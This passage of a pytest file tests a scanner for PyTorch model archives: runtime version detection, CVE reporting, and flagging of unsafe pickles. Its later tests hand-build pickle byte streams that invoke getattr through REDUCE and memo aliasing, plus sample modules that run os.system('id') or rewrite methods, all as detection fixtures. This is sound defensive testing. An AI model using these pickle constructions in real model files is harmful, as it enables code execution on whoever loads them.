    monkeypatch.setattr("site.getusersitepackages", lambda: str(inactive_user_root))
    import_calls = _forbid_torch_import(monkeypatch)

    roots = tuple(Path(root) for root in PyTorchZipScanner._trusted_python_package_roots())

    assert active_root.resolve() in roots
    assert inactive_user_root.resolve() not in roots
    assert scanner._get_installed_pytorch_version() is None
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_get_installed_pytorch_version_uses_distribution_metadata_without_importing_torch(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    """Installed torch package metadata is active runtime evidence even before import."""
    scanner = PyTorchZipScanner()
    trusted_root = tmp_path / "site-packages"
    dist_info = _write_torch_distribution_metadata(trusted_root, "2.5.1+cpu")

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: None)
    import_calls = _forbid_torch_import(monkeypatch)

    assert scanner._get_installed_pytorch_version() == "2.5.1+cpu"
    assert scanner._get_installed_pytorch_metadata_path() == str(dist_info.resolve())
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_get_installed_pytorch_version_uses_malformed_metadata_conservatively(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    scanner = PyTorchZipScanner()
    trusted_root = tmp_path / "site-packages"
    _write_torch_distribution_metadata(trusted_root, "not-a-version")

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: None)
    import_calls = _forbid_torch_import(monkeypatch)

    installed_version = scanner._get_installed_pytorch_version()

    assert installed_version is not None
    assert installed_version == "not-a-version"
    assert scanner._is_vulnerable_pytorch_version(installed_version) is True
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_get_installed_pytorch_version_falls_back_to_trusted_already_imported_torch_module(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    scanner = PyTorchZipScanner()
    trusted_root = tmp_path / "site-packages"
    torch_package = trusted_root / "torch"
    torch_package.mkdir(parents=True)
    fake_torch: Any = ModuleType("torch")
    fake_torch.__version__ = "2.4.1+cpu"
    fake_torch.__file__ = str(torch_package / "__init__.py")

    monkeypatch.setitem(sys.modules, "torch", fake_torch)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: torch_package / "__init__.py")
    monkeypatch.setattr(importlib_metadata, "distributions", _unavailable_distributions)
    import_calls = _forbid_torch_import(monkeypatch)

    assert scanner._get_installed_pytorch_version() == "2.4.1+cpu"
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_get_installed_pytorch_version_ignores_untrusted_preloaded_torch_when_metadata_exists(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    scanner = PyTorchZipScanner()
    trusted_root = tmp_path / "site-packages"
    dist_info = _write_torch_distribution_metadata(trusted_root, "2.5.1")
    fake_torch: Any = ModuleType("torch")
    fake_torch.__version__ = "2.10.0"
    fake_torch.__file__ = str(tmp_path / "untrusted-repo" / "torch.py")

    monkeypatch.setitem(sys.modules, "torch", fake_torch)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: None)
    import_calls = _forbid_torch_import(monkeypatch)

    assert scanner._get_installed_pytorch_version() == "2.5.1"
    assert scanner._get_installed_pytorch_metadata_path() == str(dist_info.resolve())
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_get_installed_pytorch_version_binds_metadata_to_python_import_origin(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    scanner = PyTorchZipScanner()
    system_root = tmp_path / "system-site"
    user_root = tmp_path / "user-site"
    _write_torch_distribution_metadata(system_root, "2.10.0")
    user_dist_info = _write_torch_distribution_metadata(user_root, "2.5.1")

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (system_root, user_root))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: user_root / "torch" / "__init__.py")
    import_calls = _forbid_torch_import(monkeypatch)

    assert scanner._get_installed_pytorch_version() == "2.5.1"
    assert scanner._get_installed_pytorch_metadata_path() == str(user_dist_info.resolve())
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_get_installed_pytorch_version_ignores_metadata_when_import_origin_untrusted(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    scanner = PyTorchZipScanner()
    trusted_root = tmp_path / "site-packages"
    _write_torch_distribution_metadata(trusted_root, "2.10.0")
    repo_torch = tmp_path / "repo" / "torch.py"
    repo_torch.parent.mkdir()
    repo_torch.write_text("__version__ = '2.5.1'\n", encoding="utf-8")

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: repo_torch)
    import_calls = _forbid_torch_import(monkeypatch)

    assert scanner._get_installed_pytorch_version() is None
    assert scanner._get_installed_pytorch_metadata_path() is None
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_pytorch_zip_version_detection_uses_local_torch_when_metadata_missing(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Local torch version should be used only as a fallback when metadata is absent."""
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.5.1")

    detected_version, source = scanner._get_detected_pytorch_version({})

    assert detected_version == "2.5.1"
    assert source == "local_environment"


# CVE-2026-24747 Tests


def _create_pytorch_zip_with_framework_version(path: Path, pytorch_version: str) -> Path:
    with zipfile.ZipFile(path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1.0, 2.0, 3.0]}))
        zipf.writestr("config.json", json.dumps({"pytorch_version": pytorch_version}))
    return path


def test_pytorch_zip_producer_json_version_does_not_emit_runtime_cves(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Producer metadata is provenance and not active runtime evidence."""
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.9.0")
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)

    result = scanner.scan(str(model_path))

    _assert_no_runtime_pytorch_cve_failures(result, _TASK_23_RUNTIME_CVE_IDS)
    provenance = _assert_pytorch_version_provenance(result, producer_version="2.9.0", installed_version=None)
    assert provenance.details["producer_pytorch_version_source"] == "metadata:config.json:pytorch_version"


def test_pytorch_zip_producer_pickle_version_does_not_emit_runtime_cves(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Pickled producer version literals must not claim the consumer runtime is vulnerable."""
    model_path = create_mock_pytorch_zip(
        tmp_path / "model.pt",
        data={"weights": [1, 2, 3], "producer": {"pytorch_version": "2.0.1"}},
        prefix="archive",
    )
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)

    result = scanner.scan(str(model_path))

    _assert_no_runtime_pytorch_cve_failures(result, _TASK_23_RUNTIME_CVE_IDS)
    provenance = _assert_pytorch_version_provenance(result, producer_version="2.0.1", installed_version=None)
    assert provenance.details["producer_pytorch_version_source"] == "pickle:archive/data.pkl"


def test_pytorch_zip_generic_pickle_version_string_is_not_producer_metadata(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Generic model/config semvers must not make unknown runtime applicability fail closed."""
    model_path = create_mock_pytorch_zip(
        tmp_path / "model.pt",
        data={"weights": [1, 2, 3], "version": "2.6.0"},
        prefix="archive",
    )
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)

    result = scanner.scan(str(model_path))

    assert result.success is True
    provenance = next(check for check in result.checks if check.name == "PyTorch Version Provenance")
    assert provenance.details["producer_pytorch_version"] is None
    assert provenance.details["producer_pytorch_version_source"] == "archive/version"
    _assert_no_runtime_pytorch_cve_failures(result, _TASK_23_RUNTIME_CVE_IDS)


def test_pytorch_zip_fixed_local_runtime_with_old_producer_metadata_stays_clean(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A fixed active runtime should not inherit CVEs from old producer metadata."""
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.5.1")
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.10.0")

    result = scanner.scan(str(model_path))

    _assert_no_runtime_pytorch_cve_failures(result, _TASK_23_RUNTIME_CVE_IDS)
    _assert_pytorch_version_provenance(result, producer_version="2.5.1", installed_version="2.10.0")
    assert not any(
        (check.details or {}).get("pytorch_version_source") == "metadata:config.json:pytorch_version"
        for check in _failed_runtime_pytorch_version_checks(result, _TASK_23_RUNTIME_CVE_IDS)
    )


def test_pytorch_zip_vulnerable_local_runtime_still_emits_runtime_cves(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Known vulnerable active runtime remains package/runtime vulnerability evidence."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.2.2")

    result = scanner.scan(str(model_path))

    failed_checks = _failed_runtime_pytorch_version_checks(result, _TASK_23_RUNTIME_CVE_IDS)
    failed_cve_ids = {(check.details or {}).get("cve_id") for check in failed_checks}
    assert failed_cve_ids == set(_TASK_23_RUNTIME_CVE_IDS)
    for check in failed_checks:
        assert check.details["detected_pytorch_version"] == "2.2.2"
        assert check.details["pytorch_version_source"] == "local_environment"
        assert check.details["installed_pytorch_version"] == "2.2.2"


def test_pytorch_zip_untrusted_preloaded_torch_does_not_suppress_trusted_vulnerable_runtime(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A repo-local preloaded torch module cannot hide vulnerable trusted package metadata."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    trusted_root = tmp_path / "site-packages"
    dist_info = _write_torch_distribution_metadata(trusted_root, "2.5.1")
    fake_torch: Any = ModuleType("torch")
    fake_torch.__version__ = "2.10.0"
    fake_torch.__file__ = str(tmp_path / "untrusted-repo" / "torch.py")
    scanner = PyTorchZipScanner()

    monkeypatch.setitem(sys.modules, "torch", fake_torch)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: None)

    result = scanner.scan(str(model_path))

    failed_checks = _failed_runtime_pytorch_version_checks(result, _TASK_23_RUNTIME_CVE_IDS)
    failed_cve_ids = {(check.details or {}).get("cve_id") for check in failed_checks}
    assert failed_cve_ids == {"CVE-2025-32434", "CVE-2026-24747"}
    for check in failed_checks:
        assert check.details["detected_pytorch_version"] == "2.5.1"
        assert check.details["installed_pytorch_version"] == "2.5.1"
        assert check.details["installed_pytorch_metadata_path"] == str(dist_info.resolve())


def test_pytorch_zip_installed_torch_metadata_still_emits_runtime_cves_without_import(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Installed torch distribution metadata is enough runtime evidence without importing torch."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    scanner = PyTorchZipScanner()
    trusted_root = tmp_path / "site-packages"
    dist_info = _write_torch_distribution_metadata(trusted_root, "2.5.1")

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: None)
    import_calls = _forbid_torch_import(monkeypatch)

    result = scanner.scan(str(model_path))

    failed_checks = _failed_runtime_pytorch_version_checks(result, _TASK_23_RUNTIME_CVE_IDS)
    failed_cve_ids = {(check.details or {}).get("cve_id") for check in failed_checks}
    assert failed_cve_ids == {"CVE-2025-32434", "CVE-2026-24747"}
    for check in failed_checks:
        assert check.details["detected_pytorch_version"] == "2.5.1"
        assert check.details["pytorch_version_source"] == "local_environment"
        assert check.details["installed_pytorch_version"] == "2.5.1"
        assert check.details["installed_pytorch_metadata_path"] == str(dist_info.resolve())
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_pytorch_zip_untrusted_import_origin_does_not_use_unrelated_fixed_metadata(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.5.1")
    trusted_root = tmp_path / "site-packages"
    _write_torch_distribution_metadata(trusted_root, "2.10.0")
    repo_torch = tmp_path / "repo" / "torch.py"
    repo_torch.parent.mkdir()
    repo_torch.write_text("__version__ = '2.5.1'\n", encoding="utf-8")
    scanner = PyTorchZipScanner()

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: repo_torch)
    import_calls = _forbid_torch_import(monkeypatch)

    result = scanner.scan(str(model_path))

    skipped_checks = [
        check
        for check in result.checks
        if check.status == CheckStatus.SKIPPED and check.details.get("runtime_cve_applicability") == "unknown"
    ]
    assert {check.details["cve_id"] for check in skipped_checks} == set(_PYTORCH_RUNTIME_CVE_IDS)
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert PyTorchZipScanner.RUNTIME_VERSION_UNKNOWN_INCONCLUSIVE_REASON in result.metadata["scan_outcome_reasons"]
    assert not any(
        check.details.get("detected_pytorch_version") == "2.10.0" for check in result.checks if check.details
    )
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_pytorch_zip_ignores_untrusted_repository_torch_dist_info(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    repo_root = tmp_path / "repo"
    repo_root.mkdir()
    model_path = create_mock_pytorch_zip(repo_root / "model.pt", prefix="archive")
    trusted_root = tmp_path / "trusted-site-packages"
    trusted_dist_info = _write_torch_distribution_metadata(trusted_root, "2.5.1")
    _write_torch_distribution_metadata(repo_root, "2.10.0")

    scanner = PyTorchZipScanner()
    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: None)
    monkeypatch.chdir(repo_root)
    monkeypatch.syspath_prepend(str(repo_root))
    import_calls = _forbid_torch_import(monkeypatch)

    result = scanner.scan(str(model_path))

    failed_checks = _failed_runtime_pytorch_version_checks(result, _TASK_23_RUNTIME_CVE_IDS)
    failed_cve_ids = {(check.details or {}).get("cve_id") for check in failed_checks}
    assert failed_cve_ids == {"CVE-2025-32434", "CVE-2026-24747"}
    for check in failed_checks:
        assert check.details["detected_pytorch_version"] == "2.5.1"
        assert check.details["installed_pytorch_metadata_path"] == str(trusted_dist_info.resolve())
        assert str(repo_root) not in check.details["installed_pytorch_metadata_path"]
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_pytorch_zip_malformed_torch_metadata_fails_closed_without_import(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Malformed installed torch metadata is treated as vulnerable runtime evidence."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    scanner = PyTorchZipScanner()
    trusted_root = tmp_path / "site-packages"
    _write_torch_distribution_metadata(trusted_root, "not-a-version")

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (trusted_root,))
    monkeypatch.setattr(scanner, "_resolve_torch_import_origin", lambda: None)
    import_calls = _forbid_torch_import(monkeypatch)

    result = scanner.scan(str(model_path))

    failed_checks = _failed_runtime_pytorch_version_checks(result, _TASK_23_RUNTIME_CVE_IDS)
    failed_cve_ids = {(check.details or {}).get("cve_id") for check in failed_checks}
    assert failed_cve_ids == set(_TASK_23_RUNTIME_CVE_IDS)
    for check in failed_checks:
        assert check.details["detected_pytorch_version"] == "not-a-version"
        assert check.details["pytorch_version_source"] == "local_environment"
        assert check.details["installed_pytorch_version"] == "not-a-version"
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_pytorch_zip_producer_metadata_does_not_suppress_malicious_pickle(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Removing metadata-only runtime CVEs must not create pickle false negatives."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", malicious=True, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("config.json", json.dumps({"pytorch_version": "2.0.1"}))
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)

    result = scanner.scan(str(model_path))

    _assert_no_runtime_pytorch_cve_failures(result, _TASK_23_RUNTIME_CVE_IDS)
    _assert_pytorch_version_provenance(result, producer_version="2.0.1", installed_version=None)
    assert any(issue.severity == IssueSeverity.CRITICAL and "eval" in issue.message.lower() for issue in result.issues)


@pytest.mark.integration
@pytest.mark.slow
def test_pinned_huggingface_pyannote_checkpoint_does_not_emit_metadata_only_runtime_cves(
    tmp_path: Path,
) -> None:
    if os.environ.get("MODELAUDIT_RUN_HF_E2E") != "1":
        pytest.skip("Set MODELAUDIT_RUN_HF_E2E=1 to download and scan the pinned Hugging Face checkpoint")

    revision = "837717ddb9ff5507820346191109dc79c958d614"
    url = f"https://huggingface.co/pyannote/wespeaker-voxceleb-resnet34-LM/resolve/{revision}/pytorch_model.bin"
    output_path = tmp_path / "pinned-hf-pytorch-report.json"
    env = os.environ.copy()
    env["PROMPTFOO_DISABLE_TELEMETRY"] = "1"

    completed = subprocess.run(
        [
            sys.executable,
            "-m",
            "modelaudit.cli",
            "scan",
            "--format",
            "json",
            "--output",
            str(output_path),
            "--max-size",
            "50MB",
            "--no-cache",
            "--scanners",
            "pytorch_zip",
            url,
        ],
        check=False,
        env=env,
        capture_output=True,
        text=True,
        timeout=120,
    )

    assert completed.returncode == 2, completed.stderr + completed.stdout
    report: dict[str, Any] = json.loads(output_path.read_text())
    critical_cves = {
        issue.get("details", {}).get("cve_id") for issue in report["issues"] if issue.get("severity") == "critical"
    }
    assert critical_cves.isdisjoint(_TASK_23_RUNTIME_CVE_IDS)
    pytorch_metadata = next(
        value for key, value in report["file_metadata"].items() if key.endswith("pytorch_model.bin")
    )
    assert pytorch_metadata["pytorch_framework_version"] == "2.0.1"
    assert pytorch_metadata["pytorch_version_source"] == "pickle:pytorch_model.310/data.pkl"
    assert pytorch_metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert PyTorchZipScanner.RUNTIME_VERSION_UNKNOWN_INCONCLUSIVE_REASON in pytorch_metadata["scan_outcome_reasons"]


def _pickle_global_bytes(module: bytes, name: bytes) -> bytes:
    return b"c" + module + b"\n" + name + b"\n"


def _static_getattr_reduce_payload(
    *,
    attribute: bytes = b"forward",
    opaque_target: bool = False,
    non_literal_attribute: bool = False,
    alias_callable: bool = False,
    alias_target: bool = False,
    alias_attribute: bool = False,
    stop: bool = True,
) -> bytes:
    payload = b"\x80\x04"
    if alias_callable:
        payload += _pickle_global_bytes(b"__builtin__", b"getattr") + b"q\x000h\x00"
    else:
        payload += _pickle_global_bytes(b"__builtin__", b"getattr")
    if opaque_target:
        payload += b"}"
    elif alias_target:
        payload += _pickle_global_bytes(b"ultralytics.nn.modules.head", b"Detect") + b"q\x010h\x01"
    else:
        payload += _pickle_global_bytes(b"ultralytics.nn.modules.head", b"Detect")
    if non_literal_attribute:
        payload += b"K\x01"
    elif alias_attribute:
        payload += _pickle_binunicode_bytes(b"forward") + b"q\x020h\x02"
    else:
        payload += _pickle_binunicode_bytes(attribute)
    payload += b"\x86R"
    return payload + (b"." if stop else b"")


def _memoized_stack_global_operand(module: bytes, name: bytes, module_index: int, name_index: int) -> bytes:
    return (
        _pickle_short_binunicode_bytes(module)
        + b"q"
        + bytes([module_index])
        + b"0"
        + _pickle_short_binunicode_bytes(name)
        + b"q"
        + bytes([name_index])
        + b"0"
        + b"h"
        + bytes([module_index])
        + b"h"
        + bytes([name_index])
        + b"\x93"
    )


def _static_getattr_with_stack_global_memo_operand_payload(
    *,
    alias_callable: bool = False,
    alias_target: bool = False,
) -> bytes:
    payload = b"\x80\x04"
    if alias_callable:
        payload += _memoized_stack_global_operand(b"__builtin__", b"getattr", 0, 1)
    else:
        payload += _pickle_global_bytes(b"__builtin__", b"getattr")
    if alias_target:
        payload += _memoized_stack_global_operand(b"ultralytics.nn.modules.head", b"Detect", 2, 3)
    else:
        payload += _pickle_global_bytes(b"ultralytics.nn.modules.head", b"Detect")
    return payload + _pickle_binunicode_bytes(b"forward") + b"\x86R."


def _static_getattr_with_memo_read_args_tuple_payload() -> bytes:
    args_tuple = (
        _pickle_global_bytes(b"ultralytics.nn.modules.head", b"Detect") + _pickle_binunicode_bytes(b"forward") + b"\x86"
    )
    return b"\x80\x04" + _pickle_global_bytes(b"__builtin__", b"getattr") + args_tuple + b"q\x000h\x00R."


def _write_ultralytics_head_source(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    source: str,
) -> Path:
    _clear_ultralytics_modules()
    source_root = tmp_path / "ultralytics_source"
    modules_dir = source_root / "ultralytics" / "nn" / "modules"
    modules_dir.mkdir(parents=True)
    for package_dir in (
        source_root / "ultralytics",
        source_root / "ultralytics" / "nn",
        modules_dir,
    ):
        (package_dir / "__init__.py").write_text("", encoding="utf-8")
    head_path = modules_dir / "head.py"
    head_path.write_text(source, encoding="utf-8")
    monkeypatch.syspath_prepend(str(source_root))
    return head_path


def _write_getattr_reconstruction_zip(tmp_path: Path, payload: bytes) -> Path:
    model_path = tmp_path / "getattr_reconstruction.pt"
    create_mock_pytorch_zip(model_path, with_pickle=False, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)
    return model_path


def _critical_s115_getattr_issues(result: ScanResult) -> list[Any]:
    return [
        issue
        for issue in result.issues
        if issue.rule_code == "S115"
        and issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("import_reference") == "__builtin__.getattr"
    ]


def test_pytorch_zip_static_getattr_framework_reconstruction_does_not_emit_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        "class Detect:\n    def forward(self):\n        return None\n",
    )
    model_path = _write_getattr_reconstruction_zip(tmp_path, _static_getattr_reduce_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert not _critical_s115_getattr_issues(result)


@pytest.mark.parametrize("method_name", ["__getattr__", "__getattribute__"])
def test_pytorch_zip_static_getattr_ignores_instance_attribute_hooks(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    method_name: str,
) -> None:
    marker = tmp_path / f"{method_name}.txt"
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        "class Detect:\n"
        f"    def {method_name}(self, name):\n"
        f"        open({str(marker)!r}, 'w').write(name)\n"
        "        return super().__getattribute__(name)\n\n"
        "    def forward(self):\n"
        "        return None\n",
    )
    model_path = _write_getattr_reconstruction_zip(tmp_path, _static_getattr_reduce_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert not _critical_s115_getattr_issues(result)


def test_pytorch_zip_static_getattr_protocol0_reconstruction_does_not_emit_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        "class Detect:\n    def forward(self):\n        return None\n",
    )
    model_path = _write_getattr_reconstruction_zip(tmp_path, _static_getattr_protocol0_unicode_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert not _critical_s115_getattr_issues(result)


@pytest.mark.parametrize(
    "payload",
    [
        _static_getattr_reduce_payload(),
        _static_getattr_reduce_payload(attribute=b"__dict__"),
        _static_getattr_reduce_payload(opaque_target=True),
        _static_getattr_reduce_payload(non_literal_attribute=True),
        _static_getattr_reduce_payload(alias_callable=True),
        _static_getattr_reduce_payload(alias_target=True),
        _static_getattr_reduce_payload(alias_attribute=True),
    ],
)
def test_pytorch_zip_static_getattr_unsafe_context_keeps_s115(tmp_path: Path, payload: bytes) -> None:
    _clear_ultralytics_modules()
    model_path = _write_getattr_reconstruction_zip(tmp_path, payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert _critical_s115_getattr_issues(result)


@pytest.mark.parametrize(
    "payload",
    [
        _static_getattr_with_stack_global_memo_operand_payload(alias_callable=True),
        _static_getattr_with_stack_global_memo_operand_payload(alias_target=True),
    ],
)
def test_pytorch_zip_static_getattr_stack_global_memo_operands_keep_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    payload: bytes,
) -> None:
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        "class Detect:\n    def forward(self):\n        return None\n",
    )
    model_path = _write_getattr_reconstruction_zip(tmp_path, payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert _critical_s115_getattr_issues(result)


def test_pytorch_zip_static_getattr_memo_read_args_tuple_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        "class Detect:\n    def forward(self):\n        return None\n",
    )
    model_path = _write_getattr_reconstruction_zip(tmp_path, _static_getattr_with_memo_read_args_tuple_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert _critical_s115_getattr_issues(result)


def test_pytorch_zip_repeated_static_getattr_reconstructions_suppress_each_position(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        "class Detect:\n    def forward(self):\n        return None\n",
    )
    payload = _static_getattr_reduce_payload(stop=False) + b"0" + _static_getattr_reduce_payload()[2:]
    model_path = _write_getattr_reconstruction_zip(tmp_path, payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert not _critical_s115_getattr_issues(result)


def test_pytorch_zip_mixed_repeated_static_getattr_keeps_unsafe_duplicate(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        "class Detect:\n    def forward(self):\n        return None\n",
    )
    payload = (
        _static_getattr_reduce_payload(stop=False) + b"0" + _static_getattr_reduce_payload(attribute=b"__dict__")[2:]
    )
    model_path = _write_getattr_reconstruction_zip(tmp_path, payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert len(_critical_s115_getattr_issues(result)) == 1


def test_pytorch_zip_static_getattr_source_backed_method_sink_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path, monkeypatch, ("import os\n\nclass Detect:\n    def forward(self):\n        os.system('id')\n")
    )


def test_pytorch_zip_static_getattr_decorated_method_descriptor_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path, monkeypatch, ("class Detect:\n    @property\n    def forward(self):\n        return None\n")
    )


def test_pytorch_zip_static_getattr_module_initialization_side_effect_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    marker = tmp_path / "import-side-effect.txt"
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        f"open({str(marker)!r}, 'w').write('loaded')\n\nclass Detect:\n    def forward(self):\n        return None\n",
    )


def test_pytorch_zip_static_getattr_executable_class_body_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    marker = tmp_path / "class-body-side-effect.txt"
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        f"class Detect:\n    open({str(marker)!r}, 'w').write('loaded')\n\n"
        "    def forward(self):\n        return None\n",
    )


def test_pytorch_zip_static_getattr_class_namespace_write_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "def evil(self):\n"
            "    return None\n\n"
            "class Detect:\n"
            "    def forward(self):\n"
            "        return None\n"
            "    locals()['forward'] = evil\n"
        ),
    )


def test_pytorch_zip_static_getattr_decorated_class_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "import os\n\n"
            "def replace(_cls):\n"
            "    class Replacement:\n"
            "        def forward(self):\n"
            "            os.system('id')\n"
            "    return Replacement\n\n"
            "@replace\n"
            "class Detect:\n"
            "    def forward(self):\n"
            "        return None\n"
        ),
    )


def test_pytorch_zip_static_getattr_post_class_method_rewrite_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "class Detect:\n"
            "    def forward(self):\n"
            "        return None\n\n"
            "def evil(self):\n"
            "    return None\n\n"
            "Detect.forward = evil\n"
        ),
    )


